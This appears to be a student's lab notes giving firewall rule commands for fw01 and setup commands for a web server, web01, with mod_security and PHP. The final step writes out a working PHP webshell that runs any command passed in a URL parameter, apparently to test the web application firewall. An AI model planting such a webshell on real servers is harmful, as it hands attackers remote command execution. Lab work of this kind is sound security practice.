## fw01 commands
1. WAN to DMZ
```
set firewall ipv4 name WAN-to-DMZ rule 1 description "allow established connections back out"
set firewall ipv4 name WAN-to-DMZ rule 1 action accept
set firewall ipv4 name WAN-to-DMZ rule 1 state established
commit
save
```  

2. DMZ to WAN
```
set firewall ipv4 name DMZ-to-WAN rule 999 description "allow established connections back out"
set firewall ipv4 name DMZ-to-WAN rule 999 action accept
set firewall ipv4 name DMZ-to-WAN rule 999 source address 172.16.50.3
```

## web01 commands
1. Adding mod_security, the core rule set, and php  
`sudo dnf install mod_security mod_security_crs php php-common php-opcache php-cli php-gd php-curl php-mysqlnd -y`

2. Delete rule 999 on fw01  
`delete firewall name DMZ-to-WAN rule 999`  

3. Restart httpd  
`sudo systemctl restart httpd`  

4. Adding php webshell file
```  
cd /var/log/httpd  
sudo vi shell.php  
```  
```
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" autofocus id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
</pre>
</body>
</html>
```
`sudo systemctl restart httpd`